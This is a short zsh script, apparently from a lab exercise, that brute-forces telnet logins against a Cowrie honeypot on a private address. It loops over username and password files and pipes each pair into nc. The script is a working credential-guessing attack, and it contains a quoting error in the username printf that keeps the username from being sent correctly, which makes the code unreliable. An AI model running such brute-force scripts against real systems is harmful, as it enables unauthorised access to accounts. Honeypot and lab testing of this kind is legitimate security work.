#!/bin/zsh
# Telnet brute force against Cowrie (port 2223): 4 users x 6 passwords = 24 tries.
TARGET=192.168.50.20

while read -r user; do
	while read -r pass; do
		echo "Trying $user / $pass"
		#wait for the login attempt, send the username, wait, send the password, wait, leave
		{ sleep 1; printf '%s\r\n "$user"'; sleep 1; printf '%s\r\n' "$pass"; sleep 1; printf 'exit\r\n'; } \
		| timeout 8 nc -q 2 $TARGET 2223 > /dev/null
	done < ~/attacks/passlist.txt
done < ~/attacks/userlist.txt
echo "DONE"
